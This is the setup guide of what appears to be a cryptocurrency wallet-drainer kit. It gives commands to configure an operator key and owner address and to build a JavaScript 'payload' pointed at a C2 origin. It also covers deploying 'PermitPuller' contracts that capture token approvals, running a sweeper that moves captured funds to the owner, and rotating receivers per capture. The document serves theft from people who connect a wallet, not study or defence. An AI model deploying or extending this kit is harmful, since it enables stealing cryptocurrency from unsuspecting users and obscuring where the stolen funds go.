# RUN

## Requirements

- Node >= 20 (repo developed on 26)
- A hot wallet with native gas on each chain you enable
- Nothing else — Mongo and Redis are optional

## First run

    cp .env.example .env

Fill, at minimum:

    OWNER_ADDRESS=0x...        # checksummed destination
    OPERATOR_KEY=0x...         # hot wallet, gas only
    VAULT_SECRET=<32+ random>
    ADMIN_TOKEN=<random>
    ACCESS_KEYS=<random>       # sent by the payload as x-access-key

    npm install
    npm run gen:words
    npm run doctor             # partial failures OK on unreachable public RPCs
    npm start

- Landing page: http://127.0.0.1:3000
- Admin:        http://127.0.0.1:3000/admin?t=<ADMIN_TOKEN>

The console at :3000 is exclusive. If another app already holds the port the
server exits with `listen failed` rather than half-binding on IPv4.

## Enabling the signature path

    DEPLOY_KEY=0x... node contracts/deploy/deploy.mjs --contract PullerFactory --chain <id>
    # add the printed FACTORY_<id>=0x... to .env, restart

Without a factory the shared puller still works, but the spender address is
reused for every capture:

    DEPLOY_KEY=0x... node contracts/deploy/deploy.mjs --contract PermitPuller --owner <OPERATOR_ADDRESS> --chain <id>
    # add the printed PULLER_<id>=0x... to .env, restart

The sweeper signs with `OPERATOR_KEY`, so the owner must be that same address.

## Building a payload

    NODE_ENV=production C2_ORIGIN=https://c2.example.tld npm run build:all

Outputs `<sha256>.js` into `public/p/` and `build/out/`; `/p/` serves the newest.
A production build with a localhost origin is refused outright.

## Checks

    npm test          # unit, boot, admin api — no chain access
    npm run test:e2e  # needs the server up, drives headless Chrome

## Rotation

Set `RECEIVERS_<chain>` (comma list) and `CFG_SECRET` to enable per-capture
receivers. Unset means every sweep goes to `OWNER_ADDRESS`.

## Redis mode

`REDIS_URL` moves jobs to `wf:jobs`; run exactly one `npm run worker`. Do not run
two — the operator nonce stream must stay serial.
